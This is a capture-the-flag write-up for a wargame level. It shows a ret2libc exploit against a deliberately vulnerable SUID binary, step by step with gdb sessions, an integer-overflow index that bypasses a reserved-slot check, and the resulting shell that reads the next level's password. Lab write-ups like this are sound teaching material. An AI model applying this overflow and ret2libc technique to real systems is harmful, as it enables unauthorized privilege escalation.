# Project Global instructions
## log with SSH on localhost or IP shown on network (routed to 4242 in QEMU)
```bash
ssh level07@127.0.0.1 -p 42420
```

> Once logged-in, you will have to find a way to read the ".pass" file with the "level0X" user account of the next level (X = number of next level).  
This ".pass" file is located at the home root of each (level00 exclu) user.

***********************************

## LOGIN
Login: level07  
password : GbcPDRgsFK77LNnnuh7QyFYA2942Gp8yKj9KrWD8

## Check the home directory and permissions
```bash
level07@OverRide:~$ ls -l
total 12
-rwsr-s---+ 1 level08 users 11744 Sep 10  2016 level07
```
> We have an executable file level07 with the SUID bit set, owned by level08.

## Try to run the executable
```bash
level07@OverRide:~$ ./level07
----------------------------------------------------
  Welcome to wil's crappy number storage service!
----------------------------------------------------
 Commands:
    store - store a number into the data storage
    read  - read a number from the data storage
    quit  - exit the program
----------------------------------------------------
   wil has reserved some storage :>
----------------------------------------------------

Input command: store
 Number: 42
 Index: 1
 Completed store command successfully
Input command: read
 Index: 21
 Number at data[21] is 0
 Completed read command successfully
Input command: read
 Index: 1
 Number at data[1] is 42
 Completed read command successfully
Input command: quit
```
The program prompts for commands to store and read numbers from a data storage index, but does not provide any further instructions or output.

## Check the file type
```bash
level07@OverRide:~$ file level07
level07: setuid setgid ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked (uses shared libs), for GNU/Linux 2.6.24, BuildID[sha1]=0xf5b46cdb878d5a3929cc27efbda825294de5661e, not stripped
```
it’s a 32-bit ELF executable

## Decompile the executable with Ghidra software or online Decompiler Explorer (https://dogbolt.org)
- Open the executable in Ghidra, we need to import locally the executable.
```bash
❯ scp -P 42420 level07@127.0.0.1:level07 .
level07 100%   11KB 574.5KB/s   00:00
```
- Analyze the file in Ghidra (or review the provided source.c from angr here but more clearly).
- Check the decompiled code (or provided source from angr on dogbolt.org).

In the code we have the main function calling
``` c
v4 = store_number(&v3); // store a number at an index
v4 = read_number(&v3);// read a number at an index
/* Each function calls get_unum() to manage the number */
if (!(v11 ^ *((int *)x86g_use_seg_selector(v12, v13, (unsigned int)v14, 20))))
	return 0;
```
## Find the Exploit
As we can see we may try to exploit the program with a Ret2Libc exploit, since it is not protected against stack overflow.  
I tried several things, but the shellcode was not working (changing address from gdb to real exec), so I decided to use the system() function to execute a shell command directly from the main() return address.

### Get the needed addresses

We will break after all variables loading
``` c
  puts(
      "----------------------------------------------------\n  Welcome to wil\'s crappy number stora ge service!   \n----------------------------------------------------\n Commands:                                          \n    store - store a number into the data storage    \n    read  - read a number from the data storage     \n    quit  - exit the program                        \n----------------------------------------------------\n   wil has reserved some storage :>                 \n----------------------------------------------------\n"
      );
```
``` assembly
        0804884a e8 71 fc        CALL       <EXTERNAL>::puts                                 int puts(char * __s)
                 ff ff
```

- In the main function get the return address :
``` bash
level07@OverRide:~$ gdb -q ./level07
Reading symbols from /home/users/level07/level07...(no debugging symbols found)...done.
(gdb) break main
Breakpoint 1 at 0x8048729 # beginning of main function
(gdb) break *0x0804884a
Breakpoint 2 at 0x804884a # after puts() call
(gdb) r
Starting program: /home/users/level07/level07

Breakpoint 1, 0x08048729 in main ()
(gdb) print ($ebp+4)
$1 = (void *) 0xffffd63c
(gdb) print/u 0xffffd63c
$2 = 4294956604
# return address of main is 0xffffd63c (decimal 4294956604)

(gdb) print system
$3 = {<text variable, no debug info>} 0xf7e6aed0 <system>
(gdb) print/u 0xf7e6aed0
$4 = 4159090384
# system() address is 0xf7e6aed0 (decimal 4159090384)

(gdb) info proc map
process 1704
Mapped address spaces:

	Start Addr   End Addr       Size     Offset objfile
	 0x8048000  0x8049000     0x1000        0x0 /home/users/level07/level07
	 0x8049000  0x804a000     0x1000     0x1000 /home/users/level07/level07
	 0x804a000  0x804b000     0x1000     0x2000 /home/users/level07/level07
	0xf7e2b000 0xf7e2c000     0x1000        0x0
	0xf7e2c000 0xf7fcc000   0x1a0000        0x0 /lib32/libc-2.15.so
	0xf7fcc000 0xf7fcd000     0x1000   0x1a0000 /lib32/libc-2.15.so
	0xf7fcd000 0xf7fcf000     0x2000   0x1a0000 /lib32/libc-2.15.so
	0xf7fcf000 0xf7fd0000     0x1000   0x1a2000 /lib32/libc-2.15.so
	0xf7fd0000 0xf7fd4000     0x4000        0x0
	0xf7fda000 0xf7fdb000     0x1000        0x0
	0xf7fdb000 0xf7fdc000     0x1000        0x0 [vdso]
	0xf7fdc000 0xf7ffc000    0x20000        0x0 /lib32/ld-2.15.so
	0xf7ffc000 0xf7ffd000     0x1000    0x1f000 /lib32/ld-2.15.so
	0xf7ffd000 0xf7ffe000     0x1000    0x20000 /lib32/ld-2.15.so
	0xfffdd000 0xffffe000    0x21000        0x0 [stack]
(gdb) find 0xf7e2c000, 0xf7fcc000, "/bin/sh"
0xf7f897ec
1 pattern found.
(gdb) print/u 0xf7f897ec
$5 = 4160264172
# /bin/sh address is 0xf7f897ec (decimal 4160264172)

(gdb) continue
Continuing.
Breakpoint 2, 0x0804884a in main ()
(gdb) info frame
Stack level 0, frame at 0xffffd640:
 eip = 0x804884a in main; saved eip 0xf7e45513
 Arglist at 0xffffd638, args:
 Locals at 0xffffd638, Previous frame's sp is 0xffffd640
 Saved registers:
  ebx at 0xffffd62c, ebp at 0xffffd638, esi at 0xffffd630, edi at 0xffffd634, eip at 0xffffd63c
```

- Get the array address :
We have this array in main function
``` c
	unsigned int v3[100]; // [bp-0x1bc]
```

Get the address of the array from the stack frame:
``` bash
(gdb) print ($ebp-0x1bc)
$6 = (void *) 0xffffd47c
(gdb) print/u 0xffffd47c
$7 = 4294956156
# Array[100] address is at 0xffffd47c (decimal 4294956156)
```

*Addresses from main*
- Array[0] address ($ebp-0x1bc) : `0xffffd47c` (decimal 4294956156)
- Return address ($ebp+4) of `main`:  `0xffffd63c` (decimal 4294956604)

To erase with `system()` + /bin/sh :
- system() address : `0xf7e6aed0` (decimal 4159090384)
- /bin/sh address : `0xf7f897ec` (decimal 4160264172)

### Get the Overflow address :
* Get the offset index :
main return - array address
``` bash
(gdb) print ($ebp+4) - ($ebp-0x1bc)
$1 = 448 # Bytes
(gdb) print 448 / 4
$2 = 112 # index in uint32 array
```
We can try this :

``` bash
Input command: store
 Number: 4159090384
 Index: 114 # return address of main + 2, but can't use it because 114 % 3 == 0
 *** ERROR! ***
   This index is reserved for wil!
 *** ERROR! ***
 Failed to do store command
 Input command: store
 Number: 4160264172
 Index: 116 # /bin/sh address, with an offset of +2
 Completed store command successfully
Input command: quit
level07@OverRide:~$
 ```

We can't use 114, but the index is not allowed, we can to do an overflow index to bypass it.  
Base uint32 overflow index = UINT_MAX / 4 = 26^32 / 4 = 4294967296 / 4 = 1073741824  
Create the Overflow from this index value + 112 + 2 (to add the offset of the return address of main) :  
> Overflow index = 1073741824 + 112 + 2 = 1073741938 (it is %3 safe)

Check if it works :
``` bash
Input command: store
 Number: 4159090384
 Index: 1073741938
 Completed store command successfully
Input command: read
 Index: 114
 Number at data[114] is 4159090384
 Completed read command successfully
 ```

It works, we can read the value at index 114 with our overflow index.  
Now we can use this index to overwrite the return address of main with the address of `system()` and the argument with the address of `/bin/sh`.  

# Exploit

To replace with `system()` :
- system() address : `0xf7e6aed0` (decimal 4159090384) | index = 1073741938 (= [114])
- /bin/sh address : `0xf7f897ec` (decimal 4160264172) | index = 114 + 2 = [116] (to send it as an argument to system())

```bash
level07@OverRide:~$ ./level07
# ...
Input command: store
 Number: 4159090384 	# system() address instead of main return address
 Index: 1073741938 		# Overflow index to bypass reserved 114 index
 Completed store command successfully
Input command: read
 Index: 114
 Number at data[114] is 4159090384 #return
 Completed read command successfully
Input command: store
 Number: 4160264172 	# /bin/sh address
 Index: 116 			# index to send it as an argument to system()
 Completed store command successfully
Input command: quit
$ whoami
level08
$ cd ../level08
$ cat .pass
7WJ6jFBzrcjEYXudxnM3kdW7n3qyxR6tk2xGrkSC
$
```

# Access level08
```bash
level07@OverRide:~$ su level08
Password: 7WJ6jFBzrcjEYXudxnM3kdW7n3qyxR6tk2xGrkSC
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      FILE
Full RELRO      Canary found      NX disabled   No PIE          No RPATH   No RUNPATH   /home/users/level08/level08
level08@OverRide:~$
```